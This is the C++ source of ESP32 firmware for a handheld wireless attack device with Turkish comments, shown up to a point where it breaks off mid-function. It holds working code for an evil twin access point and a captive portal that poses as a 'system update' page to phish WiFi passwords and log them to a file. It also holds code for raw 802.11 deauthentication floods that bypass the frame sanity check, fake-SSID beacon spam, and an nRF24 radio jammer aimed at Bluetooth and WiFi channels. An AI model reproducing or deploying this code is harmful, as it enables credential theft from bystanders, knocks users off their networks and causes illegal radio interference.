#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <Preferences.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <SPIFFS.h>
#include "RF24.h"
#include <SPI.h>
#include <WiFi.h>
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include "esp_bt.h"
#include "esp_wifi.h"

// === Ekran Ayarlari (0.96" OLED I2C) ===
#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET    -1
Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

// === Pin Tanimlamalari ===
const int CE_PIN = 4;
const int CSN_PIN = 2;
const int BTN_NEXT = 32;    // Ileri / Sonraki Menu Butonu
const int BTN_ENTER = 12;   // Onay / Geri Butonu (Kisa tik: Gir, Basili tut: Geri)
const int BUZZER_PIN = 14;  // Pasif Buzzer

RF24 radio(CE_PIN, CSN_PIN);
Preferences preferences;

// === Evil Twin / Captive Portal & Deauth Globals ===
const byte DNS_PORT = 53;
const char* CRED_FILE = "/creds.txt";
IPAddress apIP(192, 168, 4, 1);
DNSServer dnsServer;
WebServer webServer(80);

typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
  String bssidStr;
} NetworkInfo;

std::vector<NetworkInfo> networks;
NetworkInfo selectedNetwork;

// === BLE Tarama Yapisi ===
struct BLEDeviceRecord {
  String name;
  String address;
  int rssi;
};
std::vector<BLEDeviceRecord> bleDevices;
bool bleScanning = false;
int scannedBleCount = 0;

class MyAdvertisedDeviceCallbacks: public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice advertisedDevice) {
    BLEDeviceRecord dev;
    dev.address = advertisedDevice.getAddress().toString().c_str();
    dev.rssi = advertisedDevice.getRSSI();
    if (advertisedDevice.haveName()) {
      dev.name = advertisedDevice.getName().c_str();
    } else {
      dev.name = "[Unknown]";
    }
    bool exists = false;
    for (const auto& d : bleDevices) {
      if (d.address == dev.address) {
        exists = true;
        break;
      }
    }
    if (!exists && bleDevices.size() < 10) {
      bleDevices.push_back(dev);
    }
  }
};

String currentEvilTwinSSID = "";
String lastCapturedPassword = "";
unsigned long lastScan = 0;
const unsigned long SCAN_INTERVAL = 60000;
bool hotspotActive = false;
bool deauthActive = false;
bool beaconSpamActive = false;

// Uyku Modu ve Aktivite Takibi
unsigned long lastActivityTime = 0;
bool isSleeping = false;

// Deauth Yapilari ve Sabitleri
#define DEAUTH_TYPE_SINGLE 0
#define DEAUTH_TYPE_ALL    1
#define NUM_FRAMES_PER_DEAUTH 4

struct __attribute__((packed)) mac_hdr_t {
  uint16_t frame_ctrl;
  uint16_t duration_id;
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint16_t seq_ctrl;
};

struct __attribute__((packed)) wifi_packet_t {
  mac_hdr_t hdr;
  uint8_t payload[];
};

struct __attribute__((packed)) deauth_frame_t {
  uint16_t frame_ctrl = 0x00C0;
  uint16_t duration_id = 0x013A;
  uint8_t station[6];
  uint8_t access_point[6];
  uint8_t sender[6];
  uint16_t seq_ctrl = 0;
  uint16_t reason = 7;
};

deauth_frame_t deauth_frame;
int deauth_type = DEAUTH_TYPE_SINGLE;
int eliminated_stations = 0;
unsigned long lastDeauthSendTime = 0;

// === BEACON SPAM VERILERI ===
const char targetSSIDs[] PROGMEM = {
  "c6Xyu1%R%tBet4qFQ!66gTJbauEqtaw\n"
  "0el*HbYdS!e*7UlQDa*Th1VBWQ5ogHp\n"
  "$zE#*9zUeITOGxt!@rIDWMT4lQ5w4^!\n"
  "TSMU3rXHT#8WkeD8KwJ%e6KWp3MTvqt\n"
  "PS7dk7u8W1RXTf#pNdKDnJFUZNqT!pB\n"
  "50!xw27tJjl7RpsAYsVbiHC%VBByACL\n"
  "pmiwHrfdPj&s*zXVK3&j2R56JL&klXP\n"
  "pD2X!Sjaepp4riFsPW5LHccf*$3%GQz\n"
  "i2Rt1qFcjeQN@8PVLXlfVPSd^U3NVIm\n"
  "%E^we!aDmfikzR4Zq#%ug!ChSvE2ieD\n"
  "S!0HjrbWhPuCfAG1a%Fvgx6@^zVzpTy\n"
  "Fd7H&Yuao&@gxhvKbw8VlmSOWHafUzG\n"
  "rmNMYvJMd$*2j9!ob#X9QMP6EAv#Y6p\n"
  "ky3x0GNQhploIXSvAGF@ilrP$OB!jXY\n"
  "qJZ1jUz!0t*ctNR!0lQw40a$SvhhWV1\n"
  "tV#OSjg!PyOc!yGuvpD@sy1PuMW@eJD\n"
  "vsY$gRwC8ojh@6RC%gsLXT*SAxX4@%5\n"
  "7hRYJtXAmTRj!h2m6*VSoFf0tkGhJVu\n"
  "sUftTT#kkRtx3O&A3^bjDsX3tQRbPYX\n"
  "ijisdioahiofhasihe2i13ioh1as992\n"
  "EwzOHje*Z5s&ftDG2lf4w&pB2vDVI4u\n"
  "OVEAKltApxmz5ozj9#u^Asok*wYeTj8\n"
  "ZN5Z&@D68l%v5%@cxUv5tDEgRf4*n*k\n"
  "zu5xMAx5lK&*jstrX40#fp2jWdyzVox\n"
  "TTI5bSSk*xsws*#NN7oHhjHN^eiVa%M\n"
  "myow7acI%*hano9UjpG@Db!3#dKb7F&\n"
  "8agu!VIuUBEO2*EdfH4vDz@$rs4To*j\n"
  "U@C&lth@ZgO%*zB2AD0rdn$4B4bjV2z\n"
  "6$MLLGzrK%6RCk6%EQJ2rpIPLe@w^gI\n"
  "qXhW#Tz20HbljCy5nGcTWrhhln72kx4\n"
  "KBgldjuIs7jDiS@LIR!aaBOeyr4pc7J\n"
  "C0h@fmOiBhHZX&bk5b0Uc80O7@JVflx\n"
  "YfeEK4iCV^MqtDDC1^@#GMiLl!X2eyf\n"
  "S9kC*UKb$86jQi*ne!jLG6byYWC9X@O\n"
  "xmcjYNB18OtFScjdBnw9$yT%1GOpnbD\n"
  "y*0AjXud@E@pQEGD6dZq$0Vt4OxW$2f\n"
  "0bX%6l!SzmNjg9FYpgKgBQ4gfQRTWYU\n"
  "gozkYpnrRTuTTHXbJKl#flfmB*87EgD\n"
  "wpovP$C51sVS#PDxw56NKyAZZ!UPd$*\n"
  "pSN6YGvakIZwgUi#JNyx&FFaFq@W^%s\n"
  "LgVNK#&gE7sz2B1FGr0vBEguR%7Citw\n"
  "DaTGOj45NudUzMA^Rg0Q*eAOFuLh@f3\n"
  "YLyi9Cu7jHoK$#CIwXk8XCdVJEa^WS2\n"
};

uint8_t spammerBeaconPacket[109] = {
  0x80, 0x00, 0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x00, 0x00,
  0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00,
  0xe8, 0x03,
  0x31, 0x00,
  0x00, 0x20,
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
  0x01, 0x08,
  0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
  0x03, 0x01, 0x01,
  0x30, 0x18, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02,
  0x02, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f,
  0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02,
  0x00, 0x00
};

uint8_t spammerMac[6] = {0x02, 0x00, 0x00, 0x00, 0x00, 0x01};
char emptySsidBuffer[32];
uint8_t spammerChannel = 1;
unsigned long lastSpamTime = 0;
uint32_t beaconPacketCounter = 0;

extern "C" __attribute__((weak)) int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);

IRAM_ATTR void sniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!deauthActive) return;
  const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
  if (raw_packet->rx_ctrl.sig_len < sizeof(mac_hdr_t)) return;

  const wifi_packet_t *packet = (wifi_packet_t *)raw_packet->payload;
  const mac_hdr_t *mac_header = &packet->hdr;

  uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  if (memcmp(mac_header->dest, deauth_frame.sender, 6) == 0 || memcmp(mac_header->src, deauth_frame.sender, 6) == 0) {
    if (memcmp(mac_header->dest, broadcast_mac, 6) != 0) {
      memcpy(deauth_frame.station, mac_header->dest, 6);
    } else if (memcmp(mac_header->src, broadcast_mac, 6) != 0) {
      memcpy(deauth_frame.station, mac_header->src, 6);
    }

    unsigned long currentMillis = millis();
    if (currentMillis - lastDeauthSendTime > 100) {
      lastDeauthSendTime = currentMillis;
      for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++) {
        esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
        memset(deauth_frame.station, 0xFF, 6);
        esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
      }
      eliminated_stations++;
    }
  }
}

// === TURBO JAMMER FREKANS LISTELERI ===
byte bluetooth_even_channels[] = {2,4,6,8,10,12,14,16,18,20,22,24,26,28,30,32,34,36,38,40,42,44,46,48,50,52,54,56,58,60,62,64,66,68,70,72,74,76,78,80};
byte bluetooth_odd_channels[] = {1,3,5,7,9,11,13,15,17,19,21,23,25,27,29,31,33,35,37,39,41,43,45,47,49,51,53,55,57,59,61,63,65,67,69,71,73,75,77,79};
byte wifi_channels[] = {6,7,8,9,10,11,12,13,14,15,16,17,18,22,24,26,28,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,46,48,50,52,55,56,57,58,59,60,61,62,63,64,65,66,67,68};
byte ble_channels[] = {1, 2, 3, 25, 26, 27, 79, 80, 81};
byte full_channels[] = {1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,52,53,54,55,56,57,58,59,60,61,62,63,64,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,91,92,93,94,95,96,97,98,99,100};

const int num_bluetooth_even = sizeof(bluetooth_even_channels) / sizeof(bluetooth_even_channels[0]);
const int num_bluetooth_odd = sizeof(bluetooth_odd_channels) / sizeof(bluetooth_odd_channels[0]);
const int num_wifi = sizeof(wifi_channels) / sizeof(wifi_channels[0]);
const int num_ble = sizeof(ble_channels) / sizeof(ble_channels[0]);
const int num_full = sizeof(full_channels) / sizeof(full_channels[0]);

byte current_channel = 45;
char jammer_mode = 'r';

// === Sistem Durumlari ve Menuler ===
enum AppState {
  MENU_MAIN,
  MENU_WIFI,
  WIFI_SCANNING,
  WIFI_RESULTS,
  EVIL_TWIN_SELECT_NET,
  EVIL_TWIN_CONFIRM,
  EVIL_TWIN_RUNNING,
  DEAUTH_SELECT_NET,
  DEAUTH_CONFIRM,
  DEAUTH_RUNNING,
  BEACON_SPAM_CONFIRM,
  BEACON_SPAM_RUNNING,
  MENU_BLE,
  BLE_SCANNING_STATE,
  BLE_RESULTS,
  JAMMER_SELECT_TYPE,
  JAMMER_READY,
  JAMMER_RUNNING
};

AppState currentState = MENU_MAIN;
int selectedIndex = 0;
int jammerTypeIndex = 0;
bool jammerActive = false;

unsigned long enterPressTime = 0;
bool enterPressed = false;
int scannedNetworksCount = 0;

// Fonksiyon Prototipleri
void updateDisplay();
void handleButtons();
void runCurrentModeFast();
void scanWiFiNetworks();
void startJammerEngine();
void stopJammerEngine();
void startEvilTwin();
void stopEvilTwin();
void startDeauthAttack();
void stopDeauthAttack();
void startBeaconSpam();
void stopBeaconSpam();
void startBleScan();

// === SES EFEKTLERI ===
void playSoundNext() { tone(BUZZER_PIN, 1800, 40); }
void playSoundEnter() { tone(BUZZER_PIN, 1200, 50); delay(60); tone(BUZZER_PIN, 2400, 80); }
void playSoundBack() { tone(BUZZER_PIN, 1000, 60); delay(70); tone(BUZZER_PIN, 500, 100); }
void playSoundStart() { tone(BUZZER_PIN, 2000, 40); delay(50); tone(BUZZER_PIN, 3000, 40); delay(50); tone(BUZZER_PIN, 4000, 100); }
void playSoundCaptured() {
  for (int i = 0; i < 3; i++) {
    tone(BUZZER_PIN, 2500, 100);
    delay(120);
  }
}

// === AG VE SALDIRI ISLEMLERI ===
void performScan() {
  int n = WiFi.scanNetworks(false, true);
  networks.clear();
  if (n > 0) {
    for (int i = 0; i < n && i < 20; ++i) {
      NetworkInfo net;
      net.ssid = WiFi.SSID(i);
      if (net.ssid.isEmpty()) net.ssid = "[Hidden]";
      memcpy(net.bssid, WiFi.BSSID(i), 6);
      net.ch = WiFi.channel(i);
      networks.push_back(net);
    }
  }
  WiFi.scanDelete();
}

void startBleScan() {
  bleDevices.clear();
  BLEDevice::init("");
  BLEScan* pBLEScan = BLEDevice::getScan();
  pBLEScan->setAdvertisedDeviceCallbacks(new MyAdvertisedDeviceCallbacks());
  pBLEScan->setActiveScan(true);
  pBLEScan->start(3, false);
}

void startEvilTwin() {
  WiFi.disconnect(true, true);
  delay(300);
  WiFi.softAPdisconnect(true);
  delay(300);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));

  if (WiFi.softAP(selectedNetwork.ssid.c_str(), NULL, selectedNetwork.ch)) {
    hotspotActive = true;
    currentEvilTwinSSID = selectedNetwork.ssid;
    dnsServer.stop();
    dnsServer.start(DNS_PORT, "*", apIP);

    deauth_type = DEAUTH_TYPE_SINGLE;
    memcpy(deauth_frame.access_point, selectedNetwork.bssid, 6);
    memcpy(deauth_frame.sender, selectedNetwork.bssid, 6);
    wifi_second_chan_t sec_chan = WIFI_SECOND_CHAN_NONE;
    esp_wifi_set_channel(selectedNetwork.ch, sec_chan);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&sniffer);
    deauthActive = true;
  }
}

void stopEvilTwin() {
  hotspotActive = false;
  deauthActive = false;
  esp_wifi_set_promiscuous(false);
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
  delay(300);
  WiFi.mode(WIFI_STA);
}

void startDeauthAttack() {
  eliminated_stations = 0;
  deauth_type = DEAUTH_TYPE_SINGLE;
  deauth_frame.reason = 7;

  WiFi.mode(WIFI_MODE_APSTA);
  WiFi.channel(selectedNetwork.ch);

  memcpy(deauth_frame.access_point, selectedNetwork.bssid, 6);
  memcpy(deauth_frame.sender, selectedNetwork.bssid, 6);
  memset(deauth_frame.station, 0xFF, 6);

  wifi_second_chan_t sec_chan = WIFI_SECOND_CHAN_NONE;
  esp_wifi_set_channel(selectedNetwork.ch, sec_chan);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&sniffer);
  deauthActive = true;
}

void stopDeauthAttack() {
  deauthActive = false;
  esp_wifi_set_promiscuous(false);
}

void startBeaconSpam() {
  WiFi.mode(WIFI_STA);
  spammerChannel = random(1, 14);
  esp_wifi_set_channel(spammerChannel, WIFI_SECOND_CHAN_NONE);
  beaconPacketCounter = 0;
  beaconSpamActive = true;
}

void stopBeaconSpam() {
  beaconSpamActive = false;
}

void runBeaconSpamTick() {
  uint32_t currentMillis = millis();
  if (currentMillis - lastSpamTime > 100) {
    lastSpamTime = currentMillis;

    int i = 0;
    int j = 0;
    int currentSsidNumber = 1;
    char tempChar;
    int totalSsidsLength = strlen_P(targetSSIDs);

    spammerChannel = random(1, 14);
    esp_wifi_set_channel(spammerChannel, WIFI_SECOND_CHAN_NONE);

    while (i < totalSsidsLength) {
      j = 0;
      do {
        tempChar = pgm_read_byte(targetSSIDs + i + j);
        j++;
      } while (tempChar != '\n' && j <= 32 && i + j < totalSsidsLength);

      uint8_t ssidLength = j - 1;

      spammerMac[5] = currentSsidNumber;
      currentSsidNumber++;

      memcpy(&spammerBeaconPacket[10], spammerMac, 6);
      memcpy(&spammerBeaconPacket[16], spammerMac, 6);
      memcpy(&spammerBeaconPacket[38], emptySsidBuffer, 32);
      memcpy_P(&spammerBeaconPacket[38], &targetSSIDs[i], ssidLength);
      spammerBeaconPacket[82] = spammerChannel;

      for (int k = 0; k < 2; k++) {
        if (esp_wifi_80211_tx(WIFI_IF_STA, spammerBeaconPacket, sizeof(spammerBeaconPacket), 0) == 0) {
          beaconPacketCounter++;
        }
        delay(1);
      }
      i += j;
    }
  }
}

String generateEvilTwinPage() {
  return "<html><head><meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"></head>"
         "<body style=\"font-family:sans-serif;background:#f2f2f2;text-align:center;padding-top:40px;\">"
         "<div style=\"background:white;padding:25px;border-radius:8px;max-width:320px;margin:0 auto;box-shadow:0 2px 10px rgba(0,0,0,0.1);\">"
         "<h3>Sistem Guncellemesi</h3>"
         "<p>Devam etmek icin lutfen ag sifresini giriniz:</p>"
         "<form action=\"/submit\" method=\"POST\">"
         "<input type=\"password\" name=\"password\" placeholder=\"WiFi Sifresi\" required style=\"width:100%;padding:10px;margin:10px 0;border:1px solid #ccc;border-radius:4px;\">"
         "<button type=\"submit\" style=\"width:100%;padding:10px;background:#007BFF;color:white;border:none;border-radius:4px;cursor:pointer;\">Baglan</button>"
         "</form></div></body></html>";
}

void processCaptivePortalLogin() {
  String capturedPassword = "";
  for (int i = 0; i < webServer.args(); i++) {
    if (webServer.argName(i) == "password") {
      capturedPassword = webServer.arg(i);
    }
  }
  if (capturedPassword == "" && webServer.hasArg("plain")) {
    capturedPassword = webServer.arg("plain");
  }

  if (capturedPassword != "") {
    lastCapturedPassword = capturedPassword;
    File f = SPIFFS.open(CRED_FILE, "a");
    if (f) {
      f.println("SSID: " + currentEvilTwinSSID + " | Sifre: " + capturedPassword);
      f.close();
    }
    playSoundCaptured();
  }

  webServer.sendHeader("Location", "/success");
  webServer.send(302, "text/plain", "");
}

void handleSuccess() {
  webServer.send(200, "text/html", "<html><body style='text-align:center;font-family:sans-serif;padding-top:50px;'><h2 style='color:green;'>Baglanti Basarili</h2><p>Internet erisimi saglandi.</p></body></html>");
}

// === TURBO JAMMER FONKSIYONLARI ===
void startJammerEngine() {
  esp_bt_controller_deinit();
  esp_wifi_stop();
  esp_wifi_deinit();
  esp_wifi_disconnect();

  SPI.begin(18, 19, 23, -1);
  if (radio.begin()) {
    radio.setAutoAck(false);
    radio.stopListening();
    radio.setRetries(0, 0);
    radio.setPALevel(RF24_PA_MAX, true);
    radio.setDataRate(RF24_2MBPS);
    radio.setCRCLength(RF24_CRC_DISABLED);
    radio.startConstCarrier(RF24_PA_MAX, current_channel);
    jammerActive = true;
  }
}

void stopJammerEngine() {
  if (jammerActive) {
    radio.stopConstCarrier();
    jammerActive = false;
  }
}

inline void runCurrentModeFast() {
  byte targetChannel = current_channel;

  switch (jammer_mode) {
    case 'r':
      targetChannel = (random(2) == 0) ? bluetooth_odd_channels[random(num_bluetooth_odd)]
                                       : bluetooth_even_channels[random(num_bluetooth_even)];
      break;
    case 'w': targetChannel = wifi_channels[random(num_wifi)]; break;
    case 'b': targetChannel = ble_channels[random(num_ble)]; break;
    case 'f': targetChannel = full_channels[random(num_full)]; break;
    default: break;
  }

  if (targetChannel != current_channel) {
    radio.setChannel(targetChannel);
    current_channel = targetChannel;
  }
}

// === CIFT BUTON KONTROL MANTIGI ===
void handleButtons() {
  int nextState = digitalRead(BTN_NEXT);
  int enterState = digitalRead(BTN_ENTER);
  unsigned long currentMillis = millis();

  if ((nextState == LOW || enterState == LOW) && isSleeping) {
    isSleeping = false;
    display.ssd1306_command(SSD1306_DISPLAYON);
    lastActivityTime = currentMillis;
    tone(BUZZER_PIN, 1500, 50);
    delay(200);
    return;
  }

  if (nextState == LOW) {
    lastActivityTime = currentMillis;
    playSoundNext();

    if (currentState == MENU_MAIN) {
      selectedIndex = (selectedIndex + 1) % 2;
    }
    else if (currentState == MENU_WIFI) {
      selectedIndex = (selectedIndex + 1) % 4;
    }
    else if (currentState == EVIL_TWIN_SELECT_NET || currentState == DEAUTH_SELECT_NET) {
      if (!networks.empty()) {
        selectedIndex = (selectedIndex + 1) % networks.size();
      }
    }
    else if (currentState == MENU_BLE) {
      selectedIndex = (selectedIndex + 1) % 2;
    }
    else if (currentState == JAMMER_SELECT_TYPE) {
      jammerTypeIndex = (jammerTypeIndex + 1) % 4;
    }
    delay(200);
  }

  if (enterState == LOW) {
    lastActivityTime = currentMillis;
    if (!enterPressed) {
      enterPressed = true;
      enterPressTime = currentMillis;
    }

    if (enterPressed && (currentMillis - enterPressTime > 800)) {
      playSoundBack();
      if (currentState == JAMMER_RUNNING || currentState == JAMMER_READY) {
        stopJammerEngine();
        currentState = JAMMER_SELECT_TYPE;
      }
      else if (currentState == EVIL_TWIN_RUNNING) {
        stopEvilTwin();
        currentState = MENU_WIFI;
        selectedIndex = 0;
      }
      else if (currentState == DEAUTH_RUNNING) {
        stopDeauthAttack();
        currentState = MENU_WIFI;
        selectedIndex = 0;
      }
      else if (currentState == BEACON_SPAM_RUNNING) {
        stopBeaconSpam();
        currentState = MENU_WIFI;
        selectedIndex = 0;
      }
      else if (currentState == EVIL_TWIN_SELECT_NET || currentState == EVIL_TWIN_CONFIRM || currentState == DEAUTH_SELECT_NET || currentState == DEAUTH_CONFIRM || currentState == BEACON_SPAM_CONFIRM) {
        currentState = MENU_WIFI;
        selectedIndex = 0;
      }
      else if (currentState == MENU_WIFI || currentState == MENU_BLE || currentState == WIFI_RESULTS || currentState == BLE_RESULTS || currentState == JAMMER_SELECT_TYPE) {
        currentState = MENU_MAIN;
        selectedIndex = 0;
      }
      enterPressed = false;
      delay(300);
    }
  } else {
    if (enterPressed) {
      enterPressed = false;
      if (currentMillis - enterPressTime < 800) {
        playSoundEnter();

        if (currentState == MENU_MAIN) {
          if (selectedIndex == 0) { currentState = MENU_WIFI; selectedIndex = 0; }
          else if (selectedIndex == 1) { currentState = MENU_BLE; selectedIndex = 0; }
        }
        else if (currentState == MENU_WIFI) {
          if (selectedIndex == 0) {
            currentState = WIFI_SCANNING;
            updateDisplay();
            scanWiFiNetworks();
            currentState = WIFI_RESULTS;
          }
          else if (selectedIndex == 1) {
            performScan();
            currentState = EVIL_TWIN_SELECT_NET;
            selectedIndex = 0;
          }
          else if (selectedIndex == 2) {
            performScan();
            currentState = DEAUTH_SELECT_NET;
            selectedIndex = 0;
          }
          else if (selectedIndex == 3) {
            currentState = BEACON_SPAM_CONFIRM;
          }
        }
        else if (currentState == EVIL_TWIN_SELECT_NET) {
          if (!networks.empty()) {
            selectedNetwork = networks[selectedIndex];
            currentState = EVIL_TWIN_CONFIRM;
          }
        }
        else if (currentState == EVIL_TWIN_CONFIRM) {
          playSoundStart();
          startEvilTwin();
          lastCapturedPassword = "Bekleniyor...";
          currentState = EVIL_TWIN_RUNNING;
        }
        else if (currentState == DEAUTH_SELECT_NET) {
          if (!networks.empty()) {
            selectedNetwork = networks[selectedIndex];
            currentState = DEAUTH_CONFIRM;
          }
        }
        else if (currentState == DEAUTH_CONFIRM) {
          playSoundStart();
          startDeauthAttack();
          currentState = DEAUTH_RUNNING;
        }
        else if (currentState == BEACON_SPAM_CONFIRM) {
          playSoundStart();
          startBeaconSpam();
          currentState = BEACON_SPAM_RUNNING;
        }
        else if (currentState == MENU_BLE) {
          if (selectedIndex == 0) {
            currentState = BLE_SCANNING_STATE;
            updateDisplay();
            startBleScan();
            currentState = BLE_RESULTS;
          }
          else if (selectedIndex == 1) {
            currentState = JAMMER_SELECT_TYPE;
            jammerTypeIndex = 0;
          }
        }
        else if (currentState == JAMMER_SELECT_TYPE) {
          currentState = JAMMER_READY;
        }
        else if (currentState == JAMMER_READY) {
          playSoundStart();
          if (jammerTypeIndex == 0) jammer_mode = 'r';
          else if (jammerTypeIndex == 1) jammer_mode = 'w';
          else if (jammerTypeIndex == 2) jammer_mode = 'b';
          else if (jammerTypeIndex == 3) jammer_mode = 'f';

          currentState = JAMMER_RUNNING;
          startJammerEngine();
        }
      }
    }
  }
}

void scanWiFiNetworks() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  scannedNetworksCount = WiFi.scanNetworks();
  if (scannedNetworksCount > 4) scannedNetworksCount = 4;
}

// === IKONLAR ===
void drawWifiIcon(int x, int y) {
  display.drawCircle(x, y + 10, 14, WHITE);
  display.drawCircle(x, y + 10, 10, WHITE);
  display.drawCircle(x, y + 10, 6, WHITE);
  display.fillCircle(x, y + 10, 2, WHITE);
  display.fillRect(x - 16, y + 10, 32, 16, BLACK);
}

void drawBleIcon(int x, int y) {
  display.drawLine(x, y, x, y + 20, WHITE);
  display.drawLine(x, y, x + 5, y + 5, WHITE);
  display.drawLine(x + 5, y + 5, x - 5, y + 15, WHITE);
  display.drawLine(x - 5, y + 15, x, y + 20, WHITE);
  display.drawLine(x, y + 20, x + 5, y + 15, WHITE);
  display.drawLine(x + 5, y + 15, x - 5, y + 5, WHITE);
}

// === ARAYUZ CIZIM MOTORU ===
void updateDisplay() {
  display.clearDisplay();

  display.setTextSize(1);
  display.setTextColor(WHITE);
  display.setCursor(0, 0);
  display.print(F("R3MOWER"));
  display.drawLine(0, 9, 127, 9, WHITE);

  if (currentState == MENU_MAIN) {
    display.setCursor(10, 30); display.print(F("<"));
    display.setCursor(112, 30); display.print(F(">"));

    if (selectedIndex == 0) {
      drawWifiIcon(64, 18);
      display.setCursor(52, 48); display.print(F("Wi-Fi"));
    }
    else if (selectedIndex == 1) {
      drawBleIcon(64, 18);
      display.setCursor(55, 48); display.print(F("BLE"));
    }
  }
  else if (currentState == MENU_WIFI) {
    int boxY = 11 + (selectedIndex * 13);
    if (boxY > 52) boxY = 52;
    display.drawRect(0, boxY, 128, 12, WHITE);

    display.setCursor(6, 13); display.print(selectedIndex == 0 ? "> Ag Taramasi" : "  Ag Taramasi");
    display.setCursor(6, 26); display.print(selectedIndex == 1 ? "> Evil Twin" : "  Evil Twin");
    display.setCursor(6, 39); display.print(selectedIndex == 2 ? "> Deauth" : "  Deauth");
    display.setCursor(6, 52); display.print(selectedIndex == 3 ? "> Beacon Spam" : "  Beacon Spam");
  }
  else if (currentState == EVIL_TWIN_SELECT_NET || currentState == DEAUTH_SELECT_NET) {
    display.setCursor(2, 16); display.print(F("Secili Ag:"));
    display.setCursor(2, 32);
    if (networks.empty()) {
      display.print(F("Ag bulunamadi!"));
    } else {
      String dispSsid = networks[selectedIndex].ssid;
      if (dispSsid.length() > 15) dispSsid = dispSsid.substring(0, 14) + ".";
      display.print(dispSsid);
    }
  }
  else if (currentState == EVIL_TWIN_CONFIRM || currentState == DEAUTH_CONFIRM) {
    display.setCursor(2, 16); display.print(F("Hedef:"));
    display.setCursor(2, 32);
    String dispSsid = selectedNetwork.ssid;
    if (dispSsid.length() > 15) dispSsid = dispSsid.substring(0, 14) + ".";
    display.print(dispSsid);
    display.drawRect(0, 44, 128, 18, WHITE);
    display.setCursor(6, 49); display.print(F("> Saldir"));
  }
  else if (currentState == BEACON_SPAM_CONFIRM) {
    display.setCursor(10, 16); display.print(F("Beacon Spam Modu"));
    display.setCursor(10, 30); display.print(F("Rastgele SSID Yayini"));
    display.drawRect(0, 44, 128, 18, WHITE);
    display.setCursor(6, 49); display.print(F("> Baslat"));
  }
  else if (currentState == WIFI_SCANNING) {
    drawWifiIcon(64, 20);
    display.setCursor(15, 48); display.print(F("Aglar taraniyor.."));
  }
  else if (currentState == WIFI_RESULTS) {
    display.setCursor(2, 12); display.print(F("Bulunan Aglar:"));
    display.drawLine(0, 21, 127, 21, WHITE);
    if (scannedNetworksCount == 0) {
      display.setCursor(10, 35); display.print(F("Ag bulunamadi!"));
    } else {
      for (int i = 0; i < scannedNetworksCount; i++) {
        int yPos = 24 + (i * 9);
        display.setCursor(2, yPos);
        String ssid = WiFi.SSID(i);
        if (ssid.length() > 11) ssid = ssid.substring(0, 10) + ".";
        display.print(ssid);
        display.setCursor(95, yPos);
        display.print(String(WiFi.RSSI(i)));
      }
    }
  }
  else if (currentState == MENU_BLE) {
    int boxY = 15 + (selectedIndex * 20);
    display.drawRect(0, boxY, 128, 16, WHITE);
    display.setCursor(8, 19); display.print(selectedIndex == 0 ? "> BLE Taramasi" : "  BLE Taramasi");
    display.setCursor(8, 39); display.print(selectedIndex == 1 ? "> Jammer" : "  Jammer");
  }
  else if (currentState == BLE_SCANNING_STATE) {
    drawBleIcon(64, 20);
    display.setCursor(10, 48); display.print(F("BLE Cihazlar Taranior"));
  }
  else if (currentState == BLE_RESULTS) {
    display.setCursor(2, 12); display.print(F("BLE Cihazlari:"));
    display.drawLine(0, 21, 127, 21, WHITE);
    if (bleDevices.empty()) {
      display.setCursor(10, 35); display.print(F("Cihaz bulunamadi!"));
    } else {
      for (size_t i = 0; i < bleDevices.size() && i < 4; i++) {
        int yPos = 24 + (i * 9);
        display.setCursor(2, yPos);
        String dName = bleDevices[i].name;
        if (dName.length() > 12) dName = dName.substring(0, 11) + ".";
        display.print(dName);
        display.setCursor(95, yPos);
        display.print(String(bleDevices[i].rssi));
      }
    }
  }
  else if (currentState == JAMMER_SELECT_TYPE) {
    display.drawRect(0, 13 + (jammerTypeIndex * 12), 128, 12, WHITE);

    display.setCursor(6, 15); display.print(jammerTypeIndex == 0 ? "> BT Random" : "  BT Random");
